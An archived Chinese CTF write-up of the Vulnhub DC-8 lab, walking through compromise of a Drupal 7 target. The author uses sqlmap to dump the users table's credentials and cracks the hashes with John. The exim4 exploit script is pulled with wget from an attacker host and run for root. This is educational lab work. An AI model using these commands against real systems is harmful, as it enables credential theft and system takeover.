---
title: Vulnhub-DC-8
author: Y0n3er
blog_name: Y0n3er's Blog
blog_url: https://y0n3er.github.io/
source_url: https://y0n3er.github.io/2023/07/Vulnhub-DC-8
published_at: '2023-07-10'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: 环境下载地址：https://download.vulnhub.com/dc/DC-8.zip 开始打靶访问IP，得到为Drupal 7和DC-7一模一样，没啥思路扫个目录看看版本为7.67，msf上没有啥漏洞，但是这里肯定是直接漏洞利用，于是找到了如下界面的sql注入直接上sqlmap
  1sqlmap -u "htt...
license: 版权归原作者所有
content_hash: sha256:a63a3c4b2e70ad8009558703ec128d28b72d9d390e237dc3bd10ff38d7f44678
---

> **原文标题**：Vulnhub-DC-8
> **作者 / 博客**：Y0n3er（[Y0n3er's Blog](https://y0n3er.github.io/)）
> **原文链接**：<https://y0n3er.github.io/2023/07/Vulnhub-DC-8>
> **发布日期**：2023-07-10 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 环境

下载地址：<https://download.vulnhub.com/dc/DC-8.zip>

## 开始打靶

![image-20230710214105893](./images/01.webp)

访问IP，得到为Drupal 7和DC-7一模一样，没啥思路扫个目录看看

![image-20230710214246015](./images/02.webp)

版本为7.67，msf上没有啥漏洞，但是这里肯定是直接漏洞利用，于是找到了如下界面的sql注入

![image-20230710214453951](./images/03.webp)

直接上sqlmap

```
sqlmap -u "http://192.168.75.141/?nid=1" --dbs
```

![image-20230710214534488](./images/04.webp)

```
sqlmap -u "http://192.168.75.141/?nid=1" -D d7db --table
```

然后找到如下表，进入看看

![image-20230710214636451](./images/05.webp)

最终找到字段

```
sqlmap -u "http://192.168.75.141/?nid=1" -D d7db -T users -C name,pass --dump
```

![image-20230710214656747](./images/06.webp)

接着使用jhon去爆破它，把这两行密码复制到记事本里然后去爆破

![image-20230710214708462](./images/07.webp)

爆破结果为`john/turtle`，然后在下面插入代码

![image-20230710214719930](./images/08.webp)

![image-20230710214729585](./images/09.webp)

然后将shell转为交互式shell

![image-20230710214740153](./images/10.webp)

## 提权

```
find / -perm -u=s -type f 2>/dev/null
```

![image-20230710214811512](./images/11.webp)

有个exim4这里试一下，先看下版本

![image-20230710214837694](./images/12.webp)

exim4提权需要写权限，而在这个目录下没用，那么切换到tmp目录下

![image-20230710214851580](./images/13.webp)

复制下来

```
cp /usr/share/exploitdb/exploits/linux/local/46996.sh /home/joker27
```

然后python起服务将文件下载到靶机上

```
wget "http://192.168.75.128:8000/46996.sh"
```

![image-20230710214903242](./images/14.webp)

然后赋予执行权限

```
chmod +x 46996.sh
```

执行

```
./46996.sh -m netcat
```

![image-20230710214913825](./images/15.webp)

得赶快执行，不然会失去root

![image-20230710214923860](./images/16.webp)
